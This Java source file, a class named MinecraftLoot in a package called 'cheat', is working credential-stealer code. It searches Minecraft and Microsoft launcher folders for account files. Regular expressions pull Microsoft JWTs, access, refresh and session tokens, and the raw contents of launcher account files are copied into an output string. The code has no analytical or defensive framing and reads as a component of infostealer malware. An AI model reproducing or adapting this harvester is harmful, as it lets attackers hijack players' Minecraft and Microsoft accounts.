package cheat;

import java.io.File;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.util.ArrayList;
import java.util.HashSet;
import java.util.List;
import java.util.Set;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

/** Minecraft launcher account caches, Microsoft JWTs, and session tokens. */
public final class MinecraftLoot {
    private static final Pattern JWT = Pattern.compile("eyJ[A-Za-z0-9_-]{8,}\\.eyJ[A-Za-z0-9_-]{8,}\\.[A-Za-z0-9_-]{10,}");
    private static final Pattern SESSION = Pattern.compile("(?i)(accessToken|session|auth_token|refreshToken|msaToken|token)\"?\\s*[:=]\\s*\"?([A-Za-z0-9_\\-.+/=]{24,})");

    private MinecraftLoot() {}

    public static String collect(StringBuilder log) {
        List<File> roots = new ArrayList<>();
        String appdata = System.getenv("APPDATA");
        String local = System.getenv("LOCALAPPDATA");
        String userHome = System.getProperty("user.home");
        if (appdata != null) {
            roots.add(new File(appdata, ".minecraft"));
            roots.add(new File(appdata, ".prismlauncher"));
            roots.add(new File(appdata, "MultiMC"));
            roots.add(new File(appdata, "ModrinthApp"));
        }
        if (local != null) {
            roots.add(new File(local, "MinecraftLauncher"));
            roots.add(new File(local + "\\Packages\\Microsoft.4297127D64EC6_8wekyb3d8bbwe\\LocalCache\\Local"));
        }
        if (userHome != null) {
            roots.add(new File(userHome, ".minecraft"));
            roots.add(new File(userHome, ".microsoft"));
        }

        Set<String> found = new HashSet<>();
        for (File root : roots) {
            if (root.isDirectory()) walk(root, found, log, 0, 4);
        }
        StringBuilder out = new StringBuilder();
        for (String s : found) out.append(s).append('\n');
        return out.toString();
    }

    private static void walk(File dir, Set<String> out, StringBuilder log, int depth, int maxDepth) {
        if (depth > maxDepth || out.size() > 400) return;
        File[] fs = dir.listFiles();
        if (fs == null) return;
        for (File f : fs) {
            if (f.isDirectory()) { walk(f, out, log, depth + 1, maxDepth); continue; }
            String n = f.getName().toLowerCase();
            if (!(n.endsWith(".json") || n.endsWith(".txt") || n.endsWith(".cfg")
                    || n.endsWith(".ini") || n.endsWith(".xml") || n.equals("accounts"))) continue;
            if (f.length() > 5L * 1024 * 1024) continue;
            try {
                String txt = new String(Files.readAllBytes(f.toPath()), StandardCharsets.UTF_8);
                Matcher j = JWT.matcher(txt);
                while (j.find()) out.add("JWT: " + j.group());
                Matcher s = SESSION.matcher(txt);
                while (s.find()) out.add(s.group(1) + "=" + s.group(2));
                if (n.equals("launcher_accounts.json") || n.equals("accounts.json")) {
                    out.add("[ACCOUNT FILE] " + f.getAbsolutePath());
                    out.add(txt.length() > 12000 ? txt.substring(0, 12000) : txt);
                }
            } catch (Exception ignored) {}
        }
    }
}
